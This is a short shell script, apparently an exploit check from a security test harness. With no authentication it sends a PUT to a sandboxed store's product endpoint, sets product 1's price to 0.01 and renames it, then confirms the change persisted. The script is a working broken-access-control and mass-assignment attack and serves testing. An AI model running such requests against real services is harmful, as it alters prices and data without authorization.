#!/bin/sh
# E005 — Broken Access Control (A01) em PUT /api/Products/:id (routes/products.ts:22).
# O gate isAuthorized() do PUT esta COMENTADO (server.ts:30): nenhuma auth roda antes
# do handler. ACCESS.md exige admin (deny guest/authenticated/customer). Sem token
# algum (guest), atualizamos o produto id=1 (semeado) alterando price e name — o body
# inteiro vai a product.update (mass-assign de price = money).
#
# exit 0 = vuln reproduzida (guest alterou o produto, HTTP 200 e mudanca persistida)
# exit 3 = ataque chegou mas a defesa resistiu (401/403, sem mudanca)
# exit 2 = falha de preparacao
set -u

BASE="${SANDBOX_BASE_URL:?SANDBOX_BASE_URL ausente}"

# --- Ataque: guest (sem Authorization, sem cookie) atualiza produto 1 ---
ATK='{"price":0.01,"name":"HACKED by guest E005"}'
echo "== Requisicao de ataque (sem autenticacao) =="
echo "PUT ${BASE}/api/Products/1"
echo "body: ${ATK}"
echo

RESP="$(curl -s -m 60 -w '\n%{http_code}' \
  -X PUT \
  -H 'Content-Type: application/json' \
  --data-binary "${ATK}" \
  "${BASE}/api/Products/1")" || { echo "curl ataque falhou"; exit 2; }

CODE="$(printf '%s' "${RESP}" | tail -n1)"
BODY="$(printf '%s' "${RESP}" | sed '$d')"

echo "== Resposta =="
echo "HTTP ${CODE}"
echo "${BODY}"
echo

# --- Confirmacao: a mudanca persistiu (GET publico lista produtos) ---
LIST="$(curl -s -m 60 "${BASE}/api/Products")" || { echo "curl list falhou"; exit 2; }
NEWPRICE="$(printf '%s' "${LIST}" | jq -r '.data[] | select(.id==1) | .price' 2>/dev/null)"
NEWNAME="$(printf '%s' "${LIST}" | jq -r '.data[] | select(.id==1) | .name' 2>/dev/null)"

echo "== Estado do produto 1 apos o ataque =="
echo "name=${NEWNAME} price=${NEWPRICE}"
echo

if [ "${CODE}" = "200" ] && [ "${NEWNAME}" = "HACKED by guest E005" ]; then
  echo "== VULNERAVEL =="
  echo "Guest sem token alterou o produto 1 (name/price). ACCESS.md exige admin."
  exit 0
fi

echo "== Defesa resistiu =="
exit 3
